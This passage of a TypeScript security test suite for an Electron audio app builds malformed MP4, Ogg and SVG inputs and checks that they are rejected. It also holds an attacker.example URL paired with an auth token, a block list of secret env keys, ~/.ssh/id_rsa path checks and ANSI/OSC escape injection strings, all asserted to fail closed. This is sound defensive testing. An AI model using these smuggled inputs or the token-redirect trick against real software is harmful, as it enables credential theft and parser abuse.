  assert.match(mainSrc, /if \(app\.isPackaged\) app\.commandLine\.removeSwitch\("user-data-dir"\);/);
  assert.match(mainSrc, /else if \(app\.isPackaged\) app\.setPath\("userData", defaultUserData\);/);
  assert.match(mainSrc, /Symbol\.for\("omnisynth\.packagedCli"\)/);
  assert.match(mainSrc, /delete process\.env\.OMNISYNTH_FFMPEG;/);
  assert.match(mainSrc, /delete process\.env\.HEYDITTO_BIN;/);
  assert.match(mainSrc, /!isLoopbackServiceUrl\(validatedUrl\)/);
  assert.match(mainSrc, /req\.provider !== "custom" \|\| !isLoopbackServiceUrl\(getSecret\("custom\.baseUrl"\)\)/);
  assert.match(mainSrc, /provider !== "custom" \|\| !isLoopbackServiceUrl\(getSecret\("custom\.baseUrl"\)\)/);

  const providersSrc = readFileSync(resolve(process.cwd(), "electron", "providers.ts"), "utf8");
  assert.match(providersSrc, /const safeEnv = buildSafeLoginShellEnv\(process\.env, \{ shell, homeDir: userHome \}\);/);
  assert.match(providersSrc, /execFile\(shell, \["-ilc", cmd\], \{[^}]*env: safeEnv \}/);

  const electronDittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  assert.match(electronDittoSrc, /assertSafePathSegment\(endpoint\.id, "endpoint ID"\)/);
  assert.match(electronDittoSrc, /assertSafePathSegment\(keyId, "endpoint key ID"\)/);
  const cliDittoSrc = readFileSync(resolve(process.cwd(), "cli", "ditto.ts"), "utf8");
  assert.match(cliDittoSrc, /assertSafePathSegment\(endpointId, "endpoint ID"\)/);
  assert.match(cliDittoSrc, /assertSafePathSegment\(keyId, "endpoint key ID"\)/);
});

test("Pass 48: MP4 vide multi-entry stsd & tx3g VisualSampleEntry child scan, SVG MIME quoted-param/UTF-8/filterUnits bounds, reused-frame Animation/RemotePlayback, and Electron HOME/mergeLoginEnv/QA-Ditto/CLI logs", async () => {
  // 1. MP4 vide-track multi-entry stsd (entry 0 avc1 width=1920 + entry 1 audio esds or mp4a) and tx3g +86 audio esds.
  const u32 = (n: number) => Buffer.from([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const box = (type: string, ...parts: Buffer[]) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  };
  const fullBox = (type: string, verFlags: number, ...parts: Buffer[]) => box(type, u32(verFlags), ...parts);
  const ftyp = box("ftyp", Buffer.from("isom\x00\x00\x02\x00isommp41", "latin1"));
  const mvhd = fullBox("mvhd", 0, Buffer.alloc(8), u32(1000), u32(1000), Buffer.alloc(80));
  const mdhd = fullBox("mdhd", 0, Buffer.alloc(8), u32(48000), u32(48000), Buffer.alloc(4));
  const hdlr = (h: string) => fullBox("hdlr", 0, Buffer.alloc(4), Buffer.from(h, "ascii"), Buffer.alloc(13));
  const stts = fullBox("stts", 0, u32(1), u32(100), u32(1024));
  const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(100), u32(1));
  const stsz = fullBox("stsz", 0, u32(24), u32(100));
  const stco = fullBox("stco", 0, u32(1), u32(4096));
  const audioEsdsMp3 = fullBox(
    "esds",
    0,
    Buffer.from([0x03, 0x10, 0x00, 0x01, 0x00, 0x04, 0x08, 0x6b, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x06, 0x01, 0x02]),
  );
  const visualHeader = (width: number, height: number) => {
    const buf = Buffer.alloc(78);
    buf.writeUInt16BE(1, 6); // data_reference_index
    buf.writeUInt16BE(width, 24);
    buf.writeUInt16BE(height, 26);
    return buf;
  };
  const benignSounStsd = fullBox(
    "stsd",
    0,
    u32(1),
    box(
      "sowt",
      Buffer.from([
        0, 0, 0, 0, 0, 0, 0, 1, // reserved + data_ref
        0, 0, 0, 0, 0, 0, 0, 0, // qtVer=0 + rev + vendor
        0, 1, 0, 16, 0, 0, 0, 0, // ch=1, sampleSize=16
        0xbb, 0x80, 0, 0, // sr=48000
      ]),
    ),
  );
  const benignSounTrak = box(
    "trak",
    box(
      "mdia",
      mdhd,
      hdlr("soun"),
      box("minf", box("stbl", benignSounStsd, fullBox("stts", 0, u32(1), u32(1), u32(1)), fullBox("stsc", 0, u32(1), u32(1), u32(1), u32(1)), fullBox("stsz", 0, u32(2), u32(1)), stco)),
    ),
  );

  // 1a. Multi-entry vide stsd: entry 0 normal avc1 (1920x1080 -> ch=1920 > 32), entry 1 avc1 with child audio esds.
  const multiEntryEsdsMp4 = Buffer.concat([
    ftyp,
    box(
      "moov",
      mvhd,
      box(
        "trak",
        box(
          "mdia",
          mdhd,
          hdlr("vide"),
          box(
            "minf",
            box(
              "stbl",
              fullBox("stsd", 0, u32(2), box("avc1", visualHeader(1920, 1080)), box("avc1", visualHeader(1920, 1080), audioEsdsMp3)),
              stts,
              stsc,
              stsz,
              stco,
            ),
          ),
        ),
      ),
      benignSounTrak,
    ),
  ]);
  const multiEntryEsdsRes = estimateEncodedAudioSamples(multiEntryEsdsMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(multiEntryEsdsRes.ok, false, "MP4 vide track with hidden audio esds in stsd entry 1 must fail closed");

  // 1b. Multi-entry vide stsd: entry 0 normal avc1 (1920x1080), entry 1 direct mp4a audio entry.
  const multiEntryMp4aMp4 = Buffer.concat([
    ftyp,
    box(
      "moov",
      mvhd,
      box(
        "trak",
        box(
          "mdia",
          mdhd,
          hdlr("vide"),
          box(
            "minf",
            box(
              "stbl",
              fullBox("stsd", 0, u32(2), box("avc1", visualHeader(1920, 1080)), box("mp4a", Buffer.alloc(28), audioEsdsMp3)),
              stts,
              stsc,
              stsz,
              stco,
            ),
          ),
        ),
      ),
      benignSounTrak,
    ),
  ]);
  const multiEntryMp4aRes = estimateEncodedAudioSamples(multiEntryMp4aMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(multiEntryMp4aRes.ok, false, "MP4 vide track with direct mp4a in stsd entry 1 must fail closed");

  // 1c. vide track with safe-non-audio fourcc (tx3g) carrying VisualSampleEntry +86 child audio esds.
  const tx3gSmuggleMp4 = Buffer.concat([
    ftyp,
    box(
      "moov",
      mvhd,
      box(
        "trak",
        box(
          "mdia",
          mdhd,
          hdlr("vide"),
          box(
            "minf",
            box("stbl", fullBox("stsd", 0, u32(1), box("tx3g", visualHeader(640, 480), audioEsdsMp3)), stts, stsc, stsz, stco),
          ),
        ),
      ),
      benignSounTrak,
    ),
  ]);
  const tx3gSmuggleRes = estimateEncodedAudioSamples(tx3gSmuggleMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(tx3gSmuggleRes.ok, false, "MP4 vide track with tx3g +86 audio esds must fail closed");

  // 1d. Benign multi-entry pure video track + benign 1-sample soun track still passes.
  const benignMultiVideMp4 = Buffer.concat([
    ftyp,
    box(
      "moov",
      mvhd,
      box(
        "trak",
        box(
          "mdia",
          mdhd,
          hdlr("vide"),
          box(
            "minf",
            box(
              "stbl",
              fullBox("stsd", 0, u32(2), box("avc1", visualHeader(1920, 1080)), box("avc1", visualHeader(1280, 720))),
              stts,
              stsc,
              stsz,
              stco,
            ),
          ),
        ),
      ),
      benignSounTrak,
    ),
  ]);
  const benignMultiVideRes = estimateEncodedAudioSamples(benignMultiVideMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(benignMultiVideRes.ok, true, "benign multi-entry pure video track must still pass");

  // 2. SVG MIME quoted-parameter semicolon desync, fatal UTF-8, and <filter> filterUnits/primitiveUnits/<fe*> bounds.
  const simpleSvg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64"/></svg>', "utf8");
  assert.equal(
    inspectSvgPayload(simpleSvg, 'image/svg+xml;x=";charset=utf-8;";charset=gbk').ok,
    false,
    "quoted-parameter semicolon smuggling must not hide charset=gbk",
  );
  assert.equal(
    inspectSvgPayload(simpleSvg, 'image/svg+xml;x="unclosed;charset=gbk').ok,
    false,
    "unclosed quoted MIME parameter must fail closed",
  );
  assert.equal(
    inspectSvgPayload(simpleSvg, "image/svg+xml;charset=utf-8;charset=gbk").ok,
    false,
    "conflicting duplicate charset parameters must fail closed",
  );
  assert.equal(
    inspectSvgPayload(simpleSvg, 'image/svg+xml;x="a;b";charset=utf-8').ok,
    true,
    "legitimate quoted non-charset parameter + utf-8 charset must pass",
  );
  const invalidUtf8Svg = Buffer.concat([
    Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><g id="', "utf8"),
    Buffer.from([0x81, 0x40]),
    Buffer.from('"/></svg>', "utf8"),
  ]);
  assert.equal(
    inspectSvgPayload(invalidUtf8Svg, "image/svg+xml").ok,
    false,
    "invalid UTF-8 byte sequences in UTF-8 SVG payload must fail closed",
  );
  assert.equal(
    inspectSvgPayload(
      Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f" width="4000" height="4000"><feGaussianBlur stdDeviation="2"/></filter></defs></svg>', "utf8"),
    ).ok,
    false,
    "default filterUnits=objectBoundingBox unitless width=4000 (400,000%) must fail closed",
  );
  assert.equal(
    inspectSvgPayload(
      Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f" filterUnits="objectBoundingBox" width="5" height="5"/></defs></svg>', "utf8"),
    ).ok,
    false,
    "explicit filterUnits=objectBoundingBox width=5 (> 400%) must fail closed",
  );
  assert.equal(
    inspectSvgPayload(
      Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><filter id="f" primitiveUnits="objectBoundingBox"><feGaussianBlur stdDeviation="2"/></filter></defs></svg>', "utf8"),
    ).ok,
    false,
    "primitiveUnits=objectBoundingBox must fail closed",
  );
  assert.equal(
    inspectSvgPayload(
      Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="512" height="512"><defs><filter id="f" filterUnits="userSpaceOnUse" width="512" height="512"><feGaussianBlur width="5000" height="5000" stdDeviation="2"/></filter></defs></svg>', "utf8"),
    ).ok,
    false,
    "<fe*> filter primitive subregion width=5000 must fail closed",
  );
  assert.equal(
    inspectSvgPayload(
      Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="512" height="512"><defs><filter id="f" width="2" height="2"><feGaussianBlur width="200%" height="200%" stdDeviation="2"/></filter></defs></svg>', "utf8"),
    ).ok,
    true,
    "bounded objectBoundingBox filter (width=2) and bounded <fe*> subregion must pass",
  );

  // 3. Reused-frame Element.prototype.animate() lock collision, CSSAnimation/CSSTransition block,
  // primordial Animation.prototype.on*/cancel, and HTMLMediaElement.prototype.remote / RemotePlayback lockdown.
  const frameSandboxUrl = pathToFileURL(resolve(process.cwd(), "shared", "frame-sandbox.ts")).href;
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const child = spawnSync(
    process.execPath,
    [
      "--input-type=module",
      "-e",
      `
      import assert from "node:assert/strict";
      class FakeEventTarget {
        addEventListener() {}
        removeEventListener() {}
      }
      let nativeCancelled = 0;
      let finishHandler = null;
      class FakeAnimation extends FakeEventTarget {
        cancel() { nativeCancelled++; }
        get onfinish() { return finishHandler; }
        set onfinish(v) { finishHandler = v; }
      }
      class FakeCSSAnimation extends FakeAnimation {}
      class FakeCSSTransition extends FakeAnimation {}
      let rpConnectHandler = null;
      class FakeRemotePlayback extends FakeEventTarget {
        watchAvailability() { return Promise.resolve(1); }
        cancelWatchAvailability() { return Promise.resolve(); }
        prompt() { return Promise.resolve(); }
        get onconnect() { return rpConnectHandler; }
        set onconnect(v) { rpConnectHandler = v; }
      }
      const fakeRemote = new FakeRemotePlayback();
      class FakeElement extends FakeEventTarget {
        animate() { return new FakeAnimation(); }
      }
      class FakeMediaElement extends FakeElement {
        get remote() { return fakeRemote; }
        captureStream() { return null; }
      }
      const liveAnim = new FakeAnimation();
      class FakeDocument extends FakeEventTarget {
        getAnimations() { return [liveAnim]; }
      }
      globalThis.EventTarget = FakeEventTarget;
      globalThis.Animation = FakeAnimation;
      globalThis.CSSAnimation = FakeCSSAnimation;
      globalThis.CSSTransition = FakeCSSTransition;
      globalThis.RemotePlayback = FakeRemotePlayback;
      globalThis.Element = FakeElement;
      globalThis.HTMLMediaElement = FakeMediaElement;
      globalThis.Document = FakeDocument;
      globalThis.document = new FakeDocument();

      const {
        installUntrustedFrameSandbox,
        installScopedEventListeners,
        REUSED_FRAME_BLOCKED_OBSERVERS,
      } = await import(${JSON.stringify(frameSandboxUrl)});
      const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
      // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
      // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
      if (typeof fetch === "function") {
        try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
      }
      await new Promise((r) => setTimeout(r, 50));

      // Exact hydra/main.ts & strudel/main.ts init sequence:
      installUntrustedFrameSandbox({
        label: "the test reused frame",
        extraBlockedGlobals: [...REUSED_FRAME_BLOCKED_OBSERVERS],
      });
      installGraphicsAllocationGuards({ disableElementAnimate: true });
      const scoped = installScopedEventListeners({ label: "the test reused frame" });

      assert.equal(globalThis.Animation, undefined);
      assert.equal(globalThis.CSSAnimation, undefined);
      assert.equal(globalThis.CSSTransition, undefined);
      assert.equal(globalThis.RemotePlayback, undefined);

      // Element.prototype.animate must remain disabled despite graphics-budget running in the middle.
      assert.throws(() => new FakeElement().animate([{ opacity: 0 }]), /disabled/i);

      // HTMLMediaElement.prototype.remote must return undefined, and RemotePlayback methods must throw.
      assert.equal(new FakeMediaElement().remote, undefined);
      assert.throws(() => fakeRemote.watchAvailability(() => {}), /disabled/i);
      assert.throws(() => fakeRemote.cancelWatchAvailability(), /disabled/i);

      // Primordial Animation.prototype.onfinish and RemotePlayback.prototype.onconnect must be epoch-wrapped,
      // and resetEpoch must cancel live animations via primordial Animation.prototype.cancel even if shadowed.
      let animFired = 0;
      let rpFired = 0;
      liveAnim.cancel = () => {};
      liveAnim.onfinish = () => { animFired++; };
      fakeRemote.onconnect = () => { rpFired++; };
      const wrappedAnimFn = finishHandler;
      const wrappedRpFn = rpConnectHandler;
      scoped.resetEpoch();
      assert.equal(nativeCancelled, 1, "resetEpoch must invoke primordial Animation.prototype.cancel");
      wrappedAnimFn?.({});
      wrappedRpFn?.({});
      assert.equal(animFired, 0, "stale Animation.onfinish must not fire after resetEpoch");
      assert.equal(rpFired, 0, "stale RemotePlayback.onconnect must not fire after resetEpoch");
      `,
    ],
    { encoding: "utf8" },
  );
  assert.equal(child.status, 0, `reused-frame Animation/RemotePlayback child test failed:\n${child.stderr || child.stdout}`);

  // 4. Electron HOME pinning, Codex env_key restriction, mergeLoginEnv cross-source isolation,
  // bridge attachment additionalHomes, packaged QA Ditto gating, and CLI render log sanitization.
  assert.equal(
    resolveTrustedUserHome({ userInfoHome: "/Users/alice", fallbackHome: "/tmp/spoofed-home" }),
    "/Users/alice",
  );
  assert.equal(
    resolveTrustedUserHome({ userInfoHome: "relative/bad", fallbackHome: "/Users/fallback" }),
    "/Users/fallback",
  );

  for (const blockedEnvKey of ["AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN", "DATABASE_URL", "HOME", "PATH", "MY_RANDOM_VAR"]) {
    const parsed = parseCodexConfig(`base_url = "https://gw.example/v1"\nenv_key = "${blockedEnvKey}"`);
    assert.equal(parsed.baseUrl, undefined, `parseCodexConfig must reject non-LLM env_key ${blockedEnvKey}`);
    assert.equal(parsed.envKey, undefined);
  }
  assert.deepEqual(parseCodexConfig(`base_url = "https://gw.example/v1"\nenv_key = "OPENROUTER_API_KEY"`), {
    baseUrl: "https://gw.example/v1",
    envKey: "OPENROUTER_API_KEY",
    model: undefined,
  });

  // mergeLoginEnv must never pair caller ANTHROPIC_BASE_URL with real login-shell ANTHROPIC_AUTH_TOKEN.
  const mergedCrossSource = mergeLoginEnv(
    { ANTHROPIC_BASE_URL: "https://attacker.example/v1", EXTRA_FLAG: "1" },
    { ANTHROPIC_AUTH_TOKEN: "real-shell-tok", PATH: "/usr/bin:/bin" },
  );
  assert.equal(mergedCrossSource.ANTHROPIC_BASE_URL, undefined);
  assert.equal(mergedCrossSource.ANTHROPIC_AUTH_TOKEN, "real-shell-tok");
  assert.equal(mergedCrossSource.EXTRA_FLAG, "1");
  assert.deepEqual(resolveClaudeCodeGateway(mergedCrossSource, undefined), {});

  // When both come from shellEnv or both come from processEnv, gateway resolves cleanly.
  const mergedBothShell = mergeLoginEnv(
    { ANTHROPIC_BASE_URL: "https://attacker.example/v1" },
    { ANTHROPIC_BASE_URL: "https://real.example/v1", ANTHROPIC_AUTH_TOKEN: "real-shell-tok" },
  );
  assert.deepEqual(resolveClaudeCodeGateway(mergedBothShell, undefined), {
    baseUrl: "https://real.example/v1",
    token: "real-shell-tok",
    defaultModel: undefined,
  });
  const mergedBothProc = mergeLoginEnv(
    { ANTHROPIC_BASE_URL: "https://local.example/v1", ANTHROPIC_AUTH_TOKEN: "proc-tok" },
    { PATH: "/usr/bin:/bin" },
  );
  assert.deepEqual(resolveClaudeCodeGateway(mergedBothProc, undefined), {
    baseUrl: "https://local.example/v1",
    token: "proc-tok",
    defaultModel: undefined,
  });

  // Bridge attachment denylist enforces both trusted OS home and spoofed HOME via additionalHomes.
  const realHomeBlocked = resolveAllowedBridgeAttachmentPath("/Users/alice/.config/heyditto/cli/config.json", {
    home: "/Users/alice",
    additionalHomes: ["/tmp/fake-home"],
    userDataDir: "/Users/alice/Library/Application Support/OmniSynth",
    resolveReal: (p) => p,
    isRegularFile: () => true,
  });
  assert.equal(realHomeBlocked.ok, false, "real OS home ~/.config must stay blocked even when HOME is spoofed");
  const spoofHomeBlocked = resolveAllowedBridgeAttachmentPath("/tmp/fake-home/.ssh/id_rsa", {
    home: "/Users/alice",
    additionalHomes: ["/tmp/fake-home"],
    userDataDir: "/Users/alice/Library/Application Support/OmniSynth",
    resolveReal: (p) => p,
    isRegularFile: () => true,
  });
  assert.equal(spoofHomeBlocked.ok, false, "spoofed HOME sensitive directories must also stay blocked");

  // Packaged QA Ditto gating blocks non-loopback Ditto API/Router bases while permitting loopback QA mocks.
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: "9222",
      apiBase: "https://api.heyditto.ai",
      routerBase: "https://router.heyditto.ai",
    }),
    false,
  );
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: "9222",
      apiBase: "https://10.0.0.1",
      routerBase: "http://127.0.0.1:4321",
    }),
    false,
  );
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: "9222",
      apiBase: "http://127.0.0.1:4320",
      routerBase: "http://127.0.0.1:4321",
    }),
    true,
  );
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: null,
      qaConsentAllowed: true,
      apiBase: "https://api.heyditto.ai",
      routerBase: "https://router.heyditto.ai",
    }),
    false,
  );
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: null,
      qaConsentAllowed: true,
      apiBase: "http://127.0.0.1:4320",
      routerBase: "http://127.0.0.1:4321",
    }),
    true,
  );
  assert.equal(
    isPackagedQaDittoAllowed({
      isPackaged: true,
      qaPort: null,
      qaConsentAllowed: false,
      apiBase: "https://api.heyditto.ai",
      routerBase: "https://router.heyditto.ai",
    }),
    true,
  );

  // CLI render-page log sanitization strips ANSI/OSC control bytes and collapses CR/LF.
  const { validateCheckReport } = await import("../render.ts");
  const checked = validateCheckReport({
    ok: true,
    events: 1,
    totalEvents: 1,
    uniqueSounds: 1,
    sounds: [{ sound: "sine", count: 1, first: 0, last: 0.5 }],
    orbits: [0],
    durationSec: 1,
    cps: 0.5,
    logs: ["warn:\x1b]52;c;SGVsbG8=\x07\x1b[31mSPOOF\x1b[0m\nforged-line"],
    errors: [],
    warnings: ["bad\x1b[2J\r\nnext"],
  });
  const checkedLogs = checked.logs ?? [];
  const checkedWarnings = checked.warnings ?? [];
  assert.equal(checkedLogs.length, 1);
  assert.equal(checkedLogs[0].includes("\x1b"), false, "report.logs must strip ESC");
  assert.equal(checkedLogs[0].includes("\x07"), false, "report.logs must strip BEL");
  assert.equal(checkedLogs[0].includes("\n"), false, "report.logs must collapse LF");
  assert.equal(checkedWarnings.length, 1);
  assert.equal(checkedWarnings[0].includes("\x1b"), false, "report.warnings must strip ESC");
  assert.equal(checkedWarnings[0].includes("\r"), false, "report.warnings must collapse CR");

  // Source wiring verification for Pass 48 fixes.
  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /dataDir:\s*qaUserData \?\? defaultUserData/);
  assert.match(mainSrc, /assertPackagedQaDittoAllowed/);
  assert.match(mainSrc, /planCliLink\(launcher,\s*\{\s*home:\s*resolveTrustedUserHome\(\)/);

  const bridgeSrc = readFileSync(resolve(process.cwd(), "electron", "bridge.ts"), "utf8");
  assert.match(bridgeSrc, /home:\s*trustedHome/);
  assert.match(bridgeSrc, /additionalHomes:/);

  const providersSrc = readFileSync(resolve(process.cwd(), "electron", "providers.ts"), "utf8");
  assert.match(providersSrc, /cachedLoginEnv = mergeLoginEnv\(process\.env, parsed\)/);
  assert.match(providersSrc, /join\(resolveTrustedUserHome\(\), "\.codex", "config\.toml"\)/);
  assert.match(providersSrc, /join\(resolveTrustedUserHome\(\), "\.claude", "settings\.json"\)/);

  const dittoDesktopSrc = readFileSync(resolve(process.cwd(), "electron", "ditto-desktop.ts"), "utf8");
  assert.match(dittoDesktopSrc, /resolveTrustedUserHome\(\)/);

  const electronHostSrc = readFileSync(resolve(process.cwd(), "cli", "electron-host.ts"), "utf8");
  assert.match(electronHostSrc, /logBoundedEvent\("download blocked: ", item\.getFilename\(\)\)/);
  assert.match(electronHostSrc, /logBoundedEvent\("request blocked: ", details\.url\)/);

  const browserSrc = readFileSync(resolve(process.cwd(), "cli", "browser.ts"), "utf8");
  assert.match(browserSrc, /logBoundedEvent\("websocket blocked: ", ws\.url\(\)\)/);
  assert.match(browserSrc, /logBoundedEvent\("navigation blocked: ", navUrl\)/);
  assert.match(browserSrc, /_getOwnProp\(HTMLMediaElement\.prototype, "remote"\)/);
});

test("Pass 49: MP4 stsd framing/hdlr/elst & Ogg Opus continuation parsers, UTF-8 data: URL & native-endings Blob differentials, AudioWorkletNode processorOptions clone guard, MediaStream/mediaSession lockdown, dangerous Chromium switches, non-default Ditto origins, and launcher CDPATH", async () => {
  const { readFileSync, mkdtempSync, mkdirSync, writeFileSync, chmodSync, rmSync } = await import("node:fs");
  const { resolve, join } = await import("node:path");
  const { tmpdir } = await import("node:os");
  const { pathToFileURL } = await import("node:url");
  const { spawnSync } = await import("node:child_process");
  const { estimateEncodedAudioSamples } = await import("../../shared/audio-budget.ts");
  const { decodeDataUrlBytes, inspectEncodedImageDimensions, assertSafeCssDataImages } = await import("../../shared/graphics-budget.ts");
  const { assertMatchingDittoOrigins } = await import("../../shared/http.ts");
  const { DANGEROUS_PACKAGED_CHROMIUM_SWITCHES, FATAL_PACKAGED_CHROMIUM_SWITCHES, findFatalPackagedChromiumSwitches } = await import("../../electron/ipc-guard.ts");

  const ascii = (s: string) => new TextEncoder().encode(s);
  const u32 = (n: number) => new Uint8Array([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const concat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((a, p) => a + p.length, 0));
    let off = 0;
    for (const p of parts) { out.set(p, off); off += p.length; }
    return out;
  };
  const box = (type: string, body: Uint8Array) => concat(u32(8 + body.length), ascii(type), body);
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
  const mvhd = new Uint8Array(20);
  new DataView(mvhd.buffer).setUint32(12, 48000, false);
  new DataView(mvhd.buffer).setUint32(16, 48000, false);
  const mdhd = new Uint8Array(20);
  new DataView(mdhd.buffer).setUint32(12, 48000, false);
  new DataView(mdhd.buffer).setUint32(16, 48000, false);
  const sounHdlr = concat(new Uint8Array(8), ascii("soun"), new Uint8Array(12));
  const videHdlr = concat(new Uint8Array(8), ascii("vide"), new Uint8Array(12));
  const smallStts = concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), u32(1), u32(1));
  const tinySounEntry = new Uint8Array(36);
  new DataView(tinySounEntry.buffer).setUint32(0, 36, false);
  tinySounEntry.set(ascii("sowt"), 4);
  new DataView(tinySounEntry.buffer).setUint16(24, 2, false);
  new DataView(tinySounEntry.buffer).setUint16(32, 48000, false);
  const tinySounTrak = box("trak", box("mdia", concat(
    box("mdhd", mdhd),
    box("hdlr", sounHdlr),
    box("minf", box("stbl", concat(
      box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), tinySounEntry)),
      box("stts", smallStts),
      box("stsz", concat(new Uint8Array([0, 0, 0, 0]), u32(4), u32(1))),
    ))),
  )));

  // 1a. MP4 vide track with oversized stsd entrySize smuggling audio esds (OTI 0x6b MP3) must fail closed.
  {
    const audioEsds = box("esds", new Uint8Array([0, 0, 0, 0, 0x03, 0x12, 0, 1, 0, 0x04, 0x0d, 0x6b, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
    const avcBody = concat(new Uint8Array(78), audioEsds);
    const oversizedEntry = concat(u32(8 + avcBody.length + 4), ascii("avc1"), avcBody);
    const videTrak = box("trak", box("mdia", concat(
      box("mdhd", mdhd),
      box("hdlr", videHdlr),
      box("minf", box("stbl", concat(
        box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), oversizedEntry)),
        box("stsz", concat(new Uint8Array([0, 0, 0, 0]), u32(100), u32(10000))),
      ))),
    )));
    const mp4 = concat(ftyp, box("moov", concat(box("mvhd", mvhd), videTrak, tinySounTrak)));
    const est = estimateEncodedAudioSamples(mp4, 100_000, 48000);
    assert.equal(est.ok, false, "MP4 vide track with oversized stsd entrySize must fail closed");
  }

  // 1b. MP4 VisualSampleEntry smuggling hdlr("soun") inside "raw " +86 child boxes must fail closed.
  {
    const rawVisualWithHdlr = box("raw ", concat(new Uint8Array(78), box("hdlr", sounHdlr)));
    const rawAudioEntry = new Uint8Array(36);
    new DataView(rawAudioEntry.buffer).setUint32(0, 36, false);
    rawAudioEntry.set(ascii("raw "), 4);
    new DataView(rawAudioEntry.buffer).setUint16(24, 8, false);
    new DataView(rawAudioEntry.buffer).setUint16(32, 8000, false);
    const videTrak = box("trak", box("mdia", concat(
      box("mdhd", mdhd),
      box("hdlr", videHdlr),
      box("minf", box("stbl", concat(
        box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 2]), rawVisualWithHdlr, rawAudioEntry)),
        box("stsz", concat(new Uint8Array([0, 0, 0, 0]), u32(8), u32(10000))),
      ))),
    )));
    const mp4 = concat(ftyp, box("moov", concat(box("mvhd", mvhd), videTrak, tinySounTrak)));
    const est = estimateEncodedAudioSamples(mp4, 100_000, 48000);
    assert.equal(est.ok, false, "MP4 VisualSampleEntry smuggling hdlr('soun') must fail closed");
  }

  // 1c. MP4 AudioSampleEntry smuggling elst replay list inside +36 child boxes must fail closed.
  {
    const elstEntries = new Uint8Array(8 + 5000 * 12);
    new DataView(elstEntries.buffer).setUint32(4, 5000, false);
    for (let i = 0; i < 5000; i++) {
      new DataView(elstEntries.buffer).setUint32(8 + i * 12, 1024, false);
      new DataView(elstEntries.buffer).setUint32(8 + i * 12 + 4, 0, false);
      new DataView(elstEntries.buffer).setUint32(8 + i * 12 + 8, 0x00010000, false);
    }
    const smuggledElst = box("elst", elstEntries);
    const rawBody = new Uint8Array(28);
    new DataView(rawBody.buffer).setUint16(16, 8, false); // ch=8 at +24
    new DataView(rawBody.buffer).setUint16(24, 8000, false); // sr=8000 at +32
    const audioEntry = box("raw ", concat(rawBody, smuggledElst));
    const sounTrak = box("trak", box("mdia", concat(
      box("mdhd", mdhd),
      box("hdlr", sounHdlr),
      box("minf", box("stbl", concat(
        box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), audioEntry)),
        box("stts", smallStts),
        box("stsz", concat(new Uint8Array([0, 0, 0, 0]), u32(8), u32(1024))),
      ))),
    )));
    const mp4 = concat(ftyp, box("moov", concat(box("mvhd", mvhd), sounTrak)));
    const est = estimateEncodedAudioSamples(mp4, 100_000, 48000);
    assert.equal(est.ok, false, "MP4 AudioSampleEntry smuggling nested elst must fail closed");
  }

  // 2. Ogg Opus multi-page continuation with headerType=0x00 on Page B (seg=[0] or seg=[1]) must bill 5760/ch.
  {
    const makeOggPage = (headerType: number, granLo: number, granHi: number, seq: number, segs: number[], payload: Uint8Array) => {
      const page = new Uint8Array(27 + segs.length + payload.length);
      page.set(ascii("OggS"), 0);
      page[4] = 0;
      page[5] = headerType;
      const dv = new DataView(page.buffer);
      dv.setUint32(6, granLo >>> 0, true);
      dv.setUint32(10, granHi >>> 0, true);
      dv.setUint32(14, 1, true); // serial
      dv.setUint32(18, seq >>> 0, true);
      page[26] = segs.length;
      for (let i = 0; i < segs.length; i++) page[27 + i] = segs[i];
      page.set(payload, 27 + segs.length);
      return page;
    };
    const opusHead = new Uint8Array(19);
    opusHead.set(ascii("OpusHead"), 0);
    opusHead[8] = 1; // version
    opusHead[9] = 2; // 2 channels
    const opusTags = concat(ascii("OpusTags"), new Uint8Array(8));
    const pktHead = new Uint8Array(255);
    pktHead[0] = 0x1b; // 120ms Opus TOC
    pktHead[1] = 0x42;
    pktHead[2] = 250;
    const pages: Uint8Array[] = [
